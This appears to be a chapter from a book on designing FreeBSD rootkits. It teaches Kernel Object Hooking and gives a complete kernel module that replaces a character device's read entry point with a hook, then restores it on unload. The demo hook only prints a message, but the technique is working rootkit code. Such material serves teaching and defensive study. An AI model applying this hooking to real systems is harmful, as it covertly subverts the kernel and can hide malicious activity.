Chapter 4. KERNEL OBJECT HOOKING

In the previous chapter we covered subverting the FreeBSD kernel using simple data-state changes. The discussion centered around modifying the data contained within the kernel queue data structures. In addition to record keeping, many of these structures are also directly involved in control flow, as they maintain a limited number of entry points into the kernel. Consequently, these can be hooked, too, just like the entry points discussed in [Chapter 2](https://learning.oreilly.com/library/view/designing-bsd-rootkits/9781593271428/ch02.html). This technique is referred to as Kernel Object Hooking (KOH). To demonstrate it, let's hook a character device.
Hooking a Character Device

Recall from [Chapter 1](https://learning.oreilly.com/library/view/designing-bsd-rootkits/9781593271428/ch01.html) that a character device is defined by its entries in a character device switch table.[[1](https://learning.oreilly.com/library/view/designing-bsd-rootkits/9781593271428/ch04.html#ftn.CHP-4-FN-1)] As such, by modifying these entries, you can modify the behavior of a character device. Before demonstrating this "attack," however, some background information on character device management is necessary.
The cdevp_list Tail Queue and cdev_priv Structures

In FreeBSD all active character devices are maintained on a private, doubly-linked tail queue named cdevp_list, which is defined in the file /sys/fs/devfs/devfs_devs.c as follows:

static TAILQ_HEAD(,❶ucdev_priv) cdevp_list =
    TAILQ_HEAD_INITIALIZER(cdevp_list);

As you can see, cdevp_list is composed of ❶ cdev_priv structures. The definition for struct cdev_priv can be found in the <fs/devfs/devfs_int.h> header. Here are the fields in struct cdev_priv that you'll need to understand in order to hook a character device:

TAILQ_ENTRY(cdev_priv) cdp_list;

    This field contains the linkage pointers that are associated with the cdev_priv structure, which is stored on cdevp_lst. This field is referenced during insertion, removal, and traversal of cdevp_list.
struct cdev cdp_c;

    This structure maintains the context of the character device. The definition for struct cdev can be found in the <sys/conf.h> header. The fields in struct cdev relevant to our discussion are as follows:

    char *si_name;

        This field contains the name of the character device.
    struct cdevsw *si_devsw;

        This field points to the character device's switch table.

The devmtx Mutex

The following excerpt from <fs/devfs/devfs_int.h> lists the resource access control associated with cdevp_list

extern struct mtx devmtx;

Example

As you might have guessed, in order to modify a character device's switch table, you simply have to go through cdevp_list. Listing 4-1 offers an example. This code traverses cdevp_list, looking for cd_example;[[2](https://learning.oreilly.com/library/view/designing-bsd-rootkits/9781593271428/ch04.html#ftn.CHP-4-FN-2)] if it finds it, cd_example's read entry point is replaced with a simple call hook.

#include <sys/param.h>
#include <sys/proc.h>
#include <sys/module.h>
#include <sys/kernel.h>
#include <sys/systm.h>
#include <sys/conf.h>
#include <sys/queue.h>
#include <sys/lock.h>
#include <sys/mutex.h>

#include <fs/devfs/devfs_int.h>

extern TAILQ_HEAD(,cdev_priv) cdevp_list;

d_read_t        read_hook;
d_read_t        *read;

/* read entry point hook. */
int
read_hook(struct cdev *dev, struct uio *uio, int ioflag)
{

           uprintf("You ever dance with the devil in the pale moonlight?\n");


           ❶return((*read)(dev, uio, ioflag));

}

/* The function called at load/unload. */
static int
load(struct module *module, int cmd, void *arg)
{

        int error = 0;
        struct cdev_priv *cdp;

        switch (cmd) {
        case MOD_LOAD:
                mtx_lock(&devmtx);

                /* Replace cd_example's read entry point with read_hook
                TAILQ_FOREACH(cdp, &cdevp_list, cdp_list) {
                      if (strcmp(cdp->cdp_c.si_name, "cd_example") == 0) {
                              ❷read = cdp->cdp_c.si_devsw->d_read;
                              ❸cdp->cdp_c.si_devsw->d_read = read_hook;
                              break;

                    }

                 }


               mtx_unlock(&devmtx);
               break;

           case MOD_UNLOAD:
                   mtx_lock(&devmtx);

                   /* Change everything back to normal. */

                TAILQ_FOREACH(cdp, &cdevp_list, cdp_list) {

                        if (strcmp(cdp->cdp_c.si_name, "cd_example") == 0) {

                                ❹cdp->cdp_c.si_devsw->d_read = read;
                                break;
                        }

                }


               mtx_unlock(&devmtx);
               break;


         default:

                error = EOPNOTSUPP;
                break;
        }

        return(error);

     }


     static moduledata_t cd_example_hook_mod = {
             "cd_example_hook",      /* module name */
              load,                   /* event handler */
              NULL                    /* extra data */

};

DECLARE_MODULE(cd_example_hook, cd_example_hook_mod, SI_SUB_DRIVERS,
      SI_ORDER_MIDDLE);

Listing 4.1: cd_example_hook.c

Notice that prior to ❸ replacing cd_example's read entry point, I ❷ saved the memory address of the original entry. This allows you to ❶ call and ❹ restore the original function without having to include its definition in your code.

Here are the results of interacting with cd_example after loading the above module:

$ sudo kldload ./cd_example_hook.ko
$ sudo ./interface Tell\ me\ something,\ my\ friend.
Wrote "Tell me something, my friend." to device /dev/cd_example
You ever dance with the devil in the pale moonlight?
Read "Tell me something, my friend." from device /dev/cd_example


[[1](https://learning.oreilly.com/library/view/designing-bsd-rootkits/9781593271428/ch04.html#CHP-4-FN-1)] 1 For the definition of a character device switch table, see [The cdevsw Structure](https://learning.oreilly.com/library/view/designing-bsd-rootkits/9781593271428/ch01s06.html#the_cdevsw_structure)

[[2](https://learning.oreilly.com/library/view/designing-bsd-rootkits/9781593271428/ch04.html#CHP-4-FN-2)] 2 cd_example is the character device developed in [Example](https://learning.oreilly.com/library/view/designing-bsd-rootkits/9781593271428/ch01s06.html#example-id1).